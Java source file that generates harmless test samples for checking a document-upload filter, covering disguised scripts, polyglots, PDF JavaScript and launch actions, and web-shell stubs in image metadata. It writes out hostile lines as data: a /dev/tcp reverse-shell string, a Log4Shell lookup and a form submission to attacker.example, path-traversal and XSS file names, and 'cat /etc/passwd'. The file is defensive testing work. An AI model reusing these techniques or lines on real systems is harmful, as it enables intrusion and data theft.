import org.apache.pdfbox.cos.COSName;
import org.apache.pdfbox.cos.COSStream;
import org.apache.pdfbox.pdmodel.PDDocument;
import org.apache.pdfbox.pdmodel.PDDocumentNameDictionary;
import org.apache.pdfbox.pdmodel.PDEmbeddedFilesNameTreeNode;
import org.apache.pdfbox.pdmodel.PDPage;
import org.apache.pdfbox.pdmodel.PDPageContentStream;
import org.apache.pdfbox.pdmodel.common.PDRectangle;
import org.apache.pdfbox.pdmodel.common.filespecification.PDComplexFileSpecification;
import org.apache.pdfbox.pdmodel.common.filespecification.PDEmbeddedFile;
import org.apache.pdfbox.pdmodel.font.PDType1Font;
import org.apache.pdfbox.pdmodel.font.Standard14Fonts;
import org.apache.pdfbox.pdmodel.interactive.action.PDActionJavaScript;
import org.apache.pdfbox.pdmodel.interactive.action.PDActionLaunch;
import org.apache.pdfbox.pdmodel.interactive.action.PDActionSubmitForm;
import org.apache.pdfbox.pdmodel.interactive.action.PDActionURI;
import org.apache.pdfbox.pdmodel.interactive.action.PDWindowsLaunchParams;
import org.apache.pdfbox.pdmodel.interactive.annotation.PDAnnotationLink;
import org.apache.pdfbox.pdmodel.interactive.form.PDAcroForm;
import org.apache.pdfbox.pdmodel.interactive.form.PDXFAResource;

import javax.imageio.ImageIO;
import java.awt.Color;
import java.awt.Font;
import java.awt.Graphics2D;
import java.awt.image.BufferedImage;
import java.io.ByteArrayOutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;
import java.util.zip.CRC32;
import java.util.zip.Deflater;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

/**
 * Generates HARMLESS test files that imitate real attack techniques against a
 * document-upload form. Every "payload" only prints or shows a message.
 *
 * Output: <dir>/*.bin files + manifest.tsv
 *   manifest columns: file | name sent to the server | content type sent | expected | technique
 *
 * Usage (needs PDFBox on the classpath; the run script handles this):
 *   java -cp <pdfbox jars> GenerateUploadAttackSamples.java <output-dir>
 */
public class GenerateUploadAttackSamples {

    static final String SCRIPT =
            "#!/bin/sh\n"
            + "# WebDisplay upload-security TEST FILE - HARMLESS.\n"
            + "# A real attacker would place commands here; this one only prints a message.\n"
            + "echo \"If this ran on the server, the upload filter FAILED.\"\n"
            + "echo \"simulated reverse shell: bash -i >& /dev/tcp/ATTACKER/PORT\"\n";

    static final String EICAR = "X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

    record Sample(String file, String sendName, String contentType, String expected, String technique) { }

    static final List<Sample> samples = new ArrayList<>();
    static Path out;

    public static void main(String[] args) throws Exception {
        out = Path.of(args.length > 0 ? args[0] : "upload-attack-samples");
        Files.createDirectories(out);

        byte[] jpg = photo("jpg", false);
        byte[] png = photo("png", false);
        byte[] pdf = pdf(null);

        // ----------------------------------------------------------- attacks
        save("01_script_as_pdf.bin", SCRIPT.getBytes(StandardCharsets.UTF_8), "Aadhaar_Card_Scan.pdf", "application/pdf",
                "BLOCK", "Shell script renamed to .pdf");
        save("02_script_after_jpeg_end.bin", concat(jpg, ("\n" + SCRIPT).getBytes(StandardCharsets.UTF_8)),
                "Passport_Photo.jpg", "image/jpeg", "BLOCK", "Real photo with a shell script appended after the image end");
        save("03_php_in_png_metadata.bin", pngWithText(png, "Comment", "<?php echo 'upload-security test - harmless'; ?>"),
                "PAN_Card.png", "image/png", "BLOCK", "PHP web-shell code hidden in PNG text metadata");
        save("04_pdf_javascript.bin", pdf(d -> d.getDocumentCatalog().setOpenAction(
                        new PDActionJavaScript("app.alert('WebDisplay upload-security test - harmless');"))),
                "Electricity_Bill.pdf", "application/pdf", "BLOCK", "PDF that runs JavaScript when opened");
        save("05_pdf_launch_action.bin", pdf(d -> {
                    PDActionLaunch launch = new PDActionLaunch();
                    PDWindowsLaunchParams win = new PDWindowsLaunchParams();
                    win.setFilename("cmd.exe");
                    win.setExecuteParam("/c echo upload-security test - harmless");
                    launch.setWinLaunchParams(win);
                    d.getDocumentCatalog().setOpenAction(launch);
                }),
                "Bank_Statement.pdf", "application/pdf", "BLOCK", "PDF that tries to start cmd.exe when opened");
        save("06_pdf_with_attached_script.bin", pdf(d -> {
                    PDComplexFileSpecification spec = new PDComplexFileSpecification();
                    spec.setFile("invoice_details.sh");
                    PDEmbeddedFile ef = new PDEmbeddedFile(d, new java.io.ByteArrayInputStream(SCRIPT.getBytes(StandardCharsets.UTF_8)));
                    ef.setSubtype("text/x-shellscript");
                    spec.setEmbeddedFile(ef);
                    PDEmbeddedFilesNameTreeNode tree = new PDEmbeddedFilesNameTreeNode();
                    tree.setNames(java.util.Map.of("invoice_details.sh", spec));
                    PDDocumentNameDictionary names = new PDDocumentNameDictionary(d.getDocumentCatalog());
                    names.setEmbeddedFiles(tree);
                    d.getDocumentCatalog().setNames(names);
                }),
                "Rent_Agreement.pdf", "application/pdf", "BLOCK", "PDF carrying a hidden attached shell script");
        save("07_windows_exe_as_jpg.bin", fakeExe(), "Voter_ID.jpg", "image/jpeg", "BLOCK",
                "Windows executable (EXE) renamed to .jpg");
        save("08_linux_elf_as_pdf.bin", fakeElf(), "Driving_Licence.pdf", "application/pdf", "BLOCK",
                "Linux executable (ELF) renamed to .pdf");
        save("09_zip_hidden_in_jpeg.bin", concat(jpg, zip("run.sh", SCRIPT)), "Selfie_With_ID.jpg", "image/jpeg", "BLOCK",
                "Photo with a ZIP archive of scripts glued on (JPEG/ZIP polyglot)");
        save("10_jsp_in_jpeg_comment.bin", jpegWithComment(jpg,
                        "<%@ page import=\"java.io.*\" %><% out.println(\"upload-security test - harmless\"); %>"),
                "Aadhaar_Back.jpg", "image/jpeg", "BLOCK", "JSP web-shell code hidden in the JPEG comment segment");
        save("11_script_pdf_polyglot.bin", concat(("#!/bin/sh\necho 'upload-security test - harmless'\nexit 0\n")
                        .getBytes(StandardCharsets.UTF_8), pdf), "ID_Proof.pdf", "application/pdf", "BLOCK",
                "Shell script on top, real PDF underneath (opens in PDF readers, runs as a script)");
        save("12_rlo_filename_spoof.bin", SCRIPT.getBytes(StandardCharsets.UTF_8), "Photo_‮gpj.sh",
                "image/jpeg", "BLOCK", "Name shows as 'Photo_hs.jpg' but really ends in .sh (Unicode right-to-left trick)");
        save("13_pdf_obfuscated_javascript.bin", handPdf(
                        "<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /J#61vaScript /JS (app.alert\\('upload-security test'\\)) >> >>"),
                "Utility_Bill.pdf", "application/pdf", "BLOCK", "PDF JavaScript with the keyword hex-escaped to dodge scanners");
        save("14_eicar_antivirus_test.bin", EICAR.getBytes(StandardCharsets.US_ASCII), "Address_Proof.pdf",
                "application/pdf", "BLOCK", "EICAR standard antivirus test file (antivirus must flag it)");
        save("15_html_after_png_end.bin", concat(png, "<html><script>alert('upload-security test')</script></html>"
                        .getBytes(StandardCharsets.UTF_8)), "Signature.png", "image/png", "BLOCK",
                "Real PNG with an HTML/JavaScript page appended after the image end");
        save("16_pdf_submit_form.bin", pdf(d -> {
                    PDActionSubmitForm submit = new PDActionSubmitForm();
                    PDComplexFileSpecification url = new PDComplexFileSpecification();
                    url.setFile("https://attacker.example/collect");
                    submit.setFile(url);
                    d.getDocumentCatalog().setOpenAction(submit);
                }),
                "Form16.pdf", "application/pdf", "BLOCK", "PDF that sends data to an outside server when opened");
        save("17_pdf_xfa_form.bin", pdf(d -> {
                    PDAcroForm form = new PDAcroForm(d);
                    COSStream xfa = d.getDocument().createCOSStream();
                    try (var os = xfa.createOutputStream()) {
                        os.write("<xdp:xdp xmlns:xdp=\"http://ns.adobe.com/xdp/\"><template/></xdp:xdp>".getBytes(StandardCharsets.UTF_8));
                    }
                    form.setXFA(new PDXFAResource(xfa));
                    d.getDocumentCatalog().setAcroForm(form);
                }),
                "Application_Form.pdf", "application/pdf", "BLOCK", "PDF with a dynamic XFA form (can carry scripts)");
        save("18_double_extension.bin", jpg, "id_card.php.jpg", "image/jpeg", "BLOCK",
                "Double extension .php.jpg (aimed at misconfigured servers)");
        save("19_decompression_bomb.bin", pngBomb(30000, 30000), "Scan.png", "image/png", "BLOCK",
                "Tiny PNG claiming 30000x30000 pixels (memory exhaustion)");
        save("20_log4shell_in_pdf_title.bin", pdf(d -> d.getDocumentInformation().setTitle("${jndi:ldap://attacker.example/a}")),
                "KYC_Details.pdf", "application/pdf", "BLOCK", "Log4Shell lookup hidden in the PDF title (targets logs)");
        save("21_path_traversal_name.bin", png, "../../../../opt/tomcat/webapps/ROOT/photo.png", "image/png", "BLOCK",
                "File name tries to escape the upload folder");
        save("22_xss_in_filename.bin", jpg, "<img src=x onerror=alert(1)>.jpg", "image/jpeg", "BLOCK",
                "File name carries HTML/JavaScript aimed at staff screens");
        save("23_content_type_tampered.bin", pdf, "Salary_Slip.pdf", "text/x-shellscript", "BLOCK",
                "Request altered: real PDF sent with a script content type");
        save("24_commands_without_shebang.bin", "whoami; id; uname -a; cat /etc/passwd\n".getBytes(StandardCharsets.UTF_8),
                "Payslip.pdf", "application/pdf", "BLOCK", "Shell commands (no #! line) renamed to .pdf");
        save("25_javascript_in_old_pdf_revision.bin", pdfWithOldRevisionJs(), "Tax_Receipt.pdf", "application/pdf", "BLOCK",
                "JavaScript left in an earlier revision of an incrementally-updated PDF");
        save("26_html_as_png.bin", "<!DOCTYPE html><html><body><script>alert('upload-security test')</script></body></html>"
                        .getBytes(StandardCharsets.UTF_8), "Payment_Receipt.png", "image/png", "BLOCK", "HTML page renamed to .png");
        save("27_svg_as_png.bin", "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert('upload-security test')\"/>"
                        .getBytes(StandardCharsets.UTF_8), "Logo.png", "image/png", "BLOCK", "SVG with script renamed to .png");
        save("28_pdf_javascript_link.bin", pdf(d -> {
                    PDAnnotationLink link = new PDAnnotationLink();
                    link.setRectangle(new PDRectangle(50, 700, 200, 20));
                    PDActionURI uri = new PDActionURI();
                    uri.setURI("javascript:alert('upload-security test')");
                    link.setAction(uri);
                    d.getPage(0).getAnnotations().add(link);
                }),
                "Loan_Sanction_Letter.pdf", "application/pdf", "BLOCK", "Link inside the PDF that runs javascript:");
        save("30_base64_script_in_xmp.bin", jpegWithXmp(jpg, "<x:xmpmeta xmlns:x=\"adobe:ns:meta/\"><rdf:RDF><rdf:Description "
                        + "xmlns:dc=\"http://purl.org/dc/elements/1.1/\" dc:description=\""
                        + java.util.Base64.getEncoder().encodeToString((SCRIPT + SCRIPT).getBytes(StandardCharsets.UTF_8))
                        + "\"/></rdf:RDF></x:xmpmeta>"),
                "Aadhaar_Front.jpg", "image/jpeg", "BLOCK", "Shell script Base64-encoded inside the photo's XMP metadata");
        save("31_fake_samsung_trailer.bin", concat(jpg, ("\n" + "payload-hidden-here; upload-security test").getBytes(StandardCharsets.ISO_8859_1),
                        le32(4), "SEFT".getBytes(StandardCharsets.ISO_8859_1)),
                "20261125_101531.jpg", "image/jpeg", "BLOCK", "Hidden data disguised as Samsung camera data");
        save("32_eicar_inside_pdf_attachment.bin", pdf(d -> {
                    PDComplexFileSpecification spec = new PDComplexFileSpecification();
                    spec.setFile("readme.txt");
                    spec.setEmbeddedFile(new PDEmbeddedFile(d, new java.io.ByteArrayInputStream(EICAR.getBytes(StandardCharsets.US_ASCII))));
                    PDEmbeddedFilesNameTreeNode tree = new PDEmbeddedFilesNameTreeNode();
                    tree.setNames(java.util.Map.of("readme.txt", spec));
                    PDDocumentNameDictionary names = new PDDocumentNameDictionary(d.getDocumentCatalog());
                    names.setEmbeddedFiles(tree);
                    d.getDocumentCatalog().setNames(names);
                }),
                "Property_Tax.pdf", "application/pdf", "BLOCK", "Antivirus test file hidden (compressed) inside a PDF attachment");
        save("33_javascript_on_page_open.bin", pdf(d -> {
                    var aa = new org.apache.pdfbox.pdmodel.interactive.action.PDPageAdditionalActions();
                    aa.setO(new PDActionJavaScript("app.alert('upload-security test - page open')"));
                    d.getPage(0).setActions(aa);
                }),
                "Water_Bill.pdf", "application/pdf", "BLOCK", "JavaScript that runs when page 1 is shown (not on document open)");
        save("34_deeply_nested_pdf.bin", handPdf("<< /Type /Catalog /Pages 2 0 R /X " + "[".repeat(3000) + "]".repeat(3000) + " >>"),
                "Gas_Bill.pdf", "application/pdf", "BLOCK", "PDF nested thousands of levels deep (parser crash attempt)");
        save("29_damaged_pdf.bin", Arrays.copyOf(pdf, pdf.length / 2), "Statement.pdf", "application/pdf", "BLOCK",
                "Truncated / damaged PDF (rejected as invalid, not an attack)");

        // ------------------------------------------------------- clean files
        save("c01_clean_scan.bin", pdf, "Aadhaar.pdf", "application/pdf", "ACCEPT", "Normal PDF");
        save("c02_clean_photo.bin", jpg, "Passport_Photo.jpg", "image/jpeg", "ACCEPT", "Normal JPEG photo");
        save("c03_clean_png.bin", png, "PAN_Card.png", "image/png", "ACCEPT", "Normal PNG scan");
        save("c04_phone_photo_exif_xmp.bin", phoneJpeg(jpg), "IMG_20261125_101530.jpg", "image/jpeg", "ACCEPT",
                "Phone photo with EXIF and XMP metadata");
        save("c05_photo_with_padding.bin", concat(jpg, new byte[2048]), "Photo.jpeg", "image/jpeg", "ACCEPT",
                "Photo with zero padding after the end (some phones/scanners do this)");
        save("c06_pdf_with_web_link.bin", pdf(d -> {
                    PDAnnotationLink link = new PDAnnotationLink();
                    link.setRectangle(new PDRectangle(50, 700, 200, 20));
                    PDActionURI uri = new PDActionURI();
                    uri.setURI("https://www.example.com/");
                    link.setAction(uri);
                    d.getPage(0).getAnnotations().add(link);
                }),
                "Electricity_Bill_Downloaded.pdf", "application/pdf", "ACCEPT", "Downloaded bill with a normal web link");
        save("c07_photo_with_preview_image.bin", concat(jpg, photo("jpg", true)), "IMG_4521.JPG", "image/jpeg", "ACCEPT",
                "Phone photo with a second (preview/depth) image after it");
        save("c08_samsung_trailer.bin", concat(jpg, samsungTrailer()), "20261125_101530.jpg", "image/jpeg", "ACCEPT",
                "Samsung photo with camera data after the image");
        save("c09_upper_case_ext.bin", png, "SCAN.PNG", "image/png", "ACCEPT", "Upper-case extension");

        StringBuilder manifest = new StringBuilder("# file\tname sent\tcontent type\texpected\ttechnique\n");
        for (Sample s : samples) {
            manifest.append(s.file).append('\t').append(s.sendName).append('\t').append(s.contentType).append('\t')
                    .append(s.expected).append('\t').append(s.technique).append('\n');
        }
        Files.writeString(out.resolve("manifest.tsv"), manifest.toString(), StandardCharsets.UTF_8);
        System.out.println("Wrote " + samples.size() + " samples to " + out.toAbsolutePath());
    }

    // ================================================================ helpers

    static void save(String file, byte[] data, String sendName, String ct, String expected, String technique) throws Exception {
        Files.write(out.resolve(file), data);
        samples.add(new Sample(file, sendName, ct, expected, technique));
    }

    static byte[] concat(byte[]... parts) {
        ByteArrayOutputStream o = new ByteArrayOutputStream();
        for (byte[] p : parts) o.writeBytes(p);
        return o.toByteArray();
    }

    static byte[] photo(String format, boolean small) throws Exception {
        int w = small ? 160 : 640, h = small ? 100 : 400;
        BufferedImage img = new BufferedImage(w, h, BufferedImage.TYPE_INT_RGB);
        Graphics2D g = img.createGraphics();
        g.setColor(new Color(235, 241, 250));
        g.fillRect(0, 0, w, h);
        g.setColor(new Color(23, 52, 93));
        g.fillRect(0, 0, w, h / 6);
        g.setColor(Color.WHITE);
        g.setFont(new Font(Font.SANS_SERIF, Font.BOLD, Math.max(10, h / 14)));
        g.drawString("SAMPLE ID CARD - TEST ONLY", 12, h / 9);
        g.setColor(new Color(120, 130, 150));
        g.fillRect(20, h / 4, w / 4, h / 2);
        g.setColor(Color.DARK_GRAY);
        g.drawString("Name: Test Customer", w / 3, h / 3);
        g.drawString("ID: XXXX XXXX 1234", w / 3, h / 2);
        g.dispose();
        ByteArrayOutputStream o = new ByteArrayOutputStream();
        ImageIO.write(img, format, o);
        return o.toByteArray();
    }

    interface PdfEdit { void apply(PDDocument d) throws Exception; }

    static byte[] pdf(PdfEdit edit) throws Exception {
        try (PDDocument d = new PDDocument()) {
            PDPage page = new PDPage(PDRectangle.A4);
            d.addPage(page);
            try (PDPageContentStream cs = new PDPageContentStream(d, page)) {
                cs.beginText();
                cs.setFont(new PDType1Font(Standard14Fonts.FontName.HELVETICA_BOLD), 18);
                cs.newLineAtOffset(60, 760);
                cs.showText("SAMPLE DOCUMENT - UPLOAD SECURITY TEST");
                cs.setFont(new PDType1Font(Standard14Fonts.FontName.HELVETICA), 12);
                cs.newLineAtOffset(0, -30);
                cs.showText("Customer: Test Customer   Account: XXXXXXXX1234");
                cs.endText();
            }
            if (edit != null) edit.apply(d);
            ByteArrayOutputStream o = new ByteArrayOutputStream();
            d.save(o);
            return o.toByteArray();
        }
    }

    /** Minimal hand-written PDF so keywords can be written exactly as an attacker would. */
    static byte[] handPdf(String catalog) {
        String[] objects = {
                catalog,
                "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
                "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>"};
        return buildPdf(objects, null);
    }

    static byte[] buildPdf(String[] objects, String extra) {
        StringBuilder sb = new StringBuilder("%PDF-1.7\n%âãÏÓ\n");
        int[] offsets = new int[objects.length];
        for (int i = 0; i < objects.length; i++) {
            offsets[i] = sb.length();
            sb.append(i + 1).append(" 0 obj\n").append(objects[i]).append("\nendobj\n");
        }
        int xref = sb.length();
        sb.append("xref\n0 ").append(objects.length + 1).append("\n0000000000 65535 f \n");
        for (int off : offsets) sb.append(String.format("%010d 00000 n \n", off));
        sb.append("trailer\n<< /Size ").append(objects.length + 1).append(" /Root 1 0 R >>\nstartxref\n")
                .append(xref).append("\n%%EOF\n");
        if (extra != null) sb.append(extra);
        return sb.toString().getBytes(StandardCharsets.ISO_8859_1);
    }

    /** Revision 1 has JavaScript; revision 2 replaces the catalog without it (JS object still in file). */
    static byte[] pdfWithOldRevisionJs() {
        byte[] first = buildPdf(new String[]{
                "<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>",
                "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
                "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] >>",
                "<< /S /JavaScript /JS (app.alert\\('upload-security test - old revision'\\)) >>"}, null);
        String base = new String(first, StandardCharsets.ISO_8859_1);
        int prevXref = Integer.parseInt(base.substring(base.lastIndexOf("startxref\n") + 10, base.lastIndexOf("\n%%EOF")).trim());
        StringBuilder sb = new StringBuilder(base);
        int objOffset = sb.length();
        sb.append("1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n");
        int xref = sb.length();
        sb.append("xref\n1 1\n").append(String.format("%010d 00000 n \n", objOffset))
                .append("trailer\n<< /Size 5 /Root 1 0 R /Prev ").append(prevXref).append(" >>\nstartxref\n")
                .append(xref).append("\n%%EOF\n");
        return sb.toString().getBytes(StandardCharsets.ISO_8859_1);
    }

    static byte[] pngWithText(byte[] png, String key, String text) {
        byte[] data = concat(key.getBytes(StandardCharsets.ISO_8859_1), new byte[]{0}, text.getBytes(StandardCharsets.ISO_8859_1));
        byte[] chunk = pngChunk("tEXt", data);
        return concat(Arrays.copyOf(png, 33), chunk, Arrays.copyOfRange(png, 33, png.length)); // after IHDR
    }

    static byte[] pngChunk(String type, byte[] data) {
        byte[] t = type.getBytes(StandardCharsets.ISO_8859_1);
        CRC32 crc = new CRC32();
        crc.update(t);
        crc.update(data);
        long c = crc.getValue();
        return concat(int32(data.length), t, data, int32((int) c));
    }

    static byte[] int32(int v) {
        return new byte[]{(byte) (v >>> 24), (byte) (v >>> 16), (byte) (v >>> 8), (byte) v};
    }

    static byte[] pngBomb(int w, int h) {
        byte[] sig = {(byte) 0x89, 'P', 'N', 'G', 13, 10, 26, 10};
        byte[] ihdr = concat(int32(w), int32(h), new byte[]{8, 2, 0, 0, 0});
        Deflater d = new Deflater(9);
        d.setInput(new byte[1000]);
        d.finish();
        byte[] buf = new byte[1000];
        int n = d.deflate(buf);
        return concat(sig, pngChunk("IHDR", ihdr), pngChunk("IDAT", Arrays.copyOf(buf, n)), pngChunk("IEND", new byte[0]));
    }

    static byte[] jpegWithComment(byte[] jpg, String comment) {
        byte[] text = comment.getBytes(StandardCharsets.ISO_8859_1);
        int len = text.length + 2;
        byte[] seg = concat(new byte[]{(byte) 0xFF, (byte) 0xFE, (byte) (len >> 8), (byte) len}, text);
        return concat(Arrays.copyOf(jpg, 2), seg, Arrays.copyOfRange(jpg, 2, jpg.length));
    }

    static byte[] phoneJpeg(byte[] jpg) {
        // Minimal EXIF (APP1) + XMP packet (APP1) like phone cameras write.
        byte[] exif = concat("Exif\0\0".getBytes(StandardCharsets.ISO_8859_1),
                new byte[]{'I', 'I', 42, 0, 8, 0, 0, 0, 0, 0, 0, 0, 0, 0});
        String xmp = "http://ns.adobe.com/xap/1.0/\0<?xpacket begin=\"﻿\" id=\"W5M0MpCehiHzreSzNTczkc9d\"?>"
                + "<x:xmpmeta xmlns:x=\"adobe:ns:meta/\"><rdf:RDF xmlns:rdf=\"http://www.w3.org/1999/02/22-rdf-syntax-ns#\">"
                + "<rdf:Description xmlns:xmp=\"http://ns.adobe.com/xap/1.0/\" xmp:CreatorTool=\"Camera App 1.0\"/>"
                + "</rdf:RDF></x:xmpmeta><?xpacket end=\"w\"?>";
        byte[] x = xmp.getBytes(StandardCharsets.UTF_8);
        byte[] app1a = concat(new byte[]{(byte) 0xFF, (byte) 0xE1, (byte) ((exif.length + 2) >> 8), (byte) (exif.length + 2)}, exif);
        byte[] app1b = concat(new byte[]{(byte) 0xFF, (byte) 0xE1, (byte) ((x.length + 2) >> 8), (byte) (x.length + 2)}, x);
        return concat(Arrays.copyOf(jpg, 2), app1a, app1b, Arrays.copyOfRange(jpg, 2, jpg.length));
    }

    static byte[] jpegWithXmp(byte[] jpg, String xmpBody) {
        byte[] x = ("http://ns.adobe.com/xap/1.0/\0" + xmpBody).getBytes(StandardCharsets.UTF_8);
        byte[] seg = concat(new byte[]{(byte) 0xFF, (byte) 0xE1, (byte) ((x.length + 2) >> 8), (byte) (x.length + 2)}, x);
        return concat(Arrays.copyOf(jpg, 2), seg, Arrays.copyOfRange(jpg, 2, jpg.length));
    }

    static byte[] samsungTrailer() {
        byte[] data = "\0\0\n\001Image_UTC_Data1732530930000".getBytes(StandardCharsets.ISO_8859_1);
        byte[] dir = "SEFH\152\0\0\0\001\0\0\0".getBytes(StandardCharsets.ISO_8859_1);
        return concat(data, dir, le32(dir.length), "SEFT".getBytes(StandardCharsets.ISO_8859_1));
    }

    static byte[] le32(int v) {
        return new byte[]{(byte) v, (byte) (v >>> 8), (byte) (v >>> 16), (byte) (v >>> 24)};
    }

    static byte[] zip(String name, String content) throws Exception {
        ByteArrayOutputStream o = new ByteArrayOutputStream();
        try (ZipOutputStream z = new ZipOutputStream(o)) {
            z.putNextEntry(new ZipEntry(name));
            z.write(content.getBytes(StandardCharsets.UTF_8));
            z.closeEntry();
        }
        return o.toByteArray();
    }

    /** Header-only imitation of a Windows EXE (not runnable). */
    static byte[] fakeExe() {
        byte[] b = new byte[512];
        b[0] = 'M';
        b[1] = 'Z';
        b[0x3C] = (byte) 0x80;
        b[0x80] = 'P';
        b[0x81] = 'E';
        byte[] msg = "This program cannot be run in DOS mode. (upload-security test - not a real program)"
                .getBytes(StandardCharsets.US_ASCII);
        System.arraycopy(msg, 0, b, 0x40, Math.min(msg.length, 0x3F));
        return b;
    }

    /** Header-only imitation of a Linux ELF executable (not runnable). */
    static byte[] fakeElf() {
        byte[] b = new byte[256];
        b[0] = 0x7F;
        b[1] = 'E';
        b[2] = 'L';
        b[3] = 'F';
        b[4] = 2;
        b[5] = 1;
        b[6] = 1;
        byte[] msg = "upload-security test - not a real program".getBytes(StandardCharsets.US_ASCII);
        System.arraycopy(msg, 0, b, 64, msg.length);
        return b;
    }
}
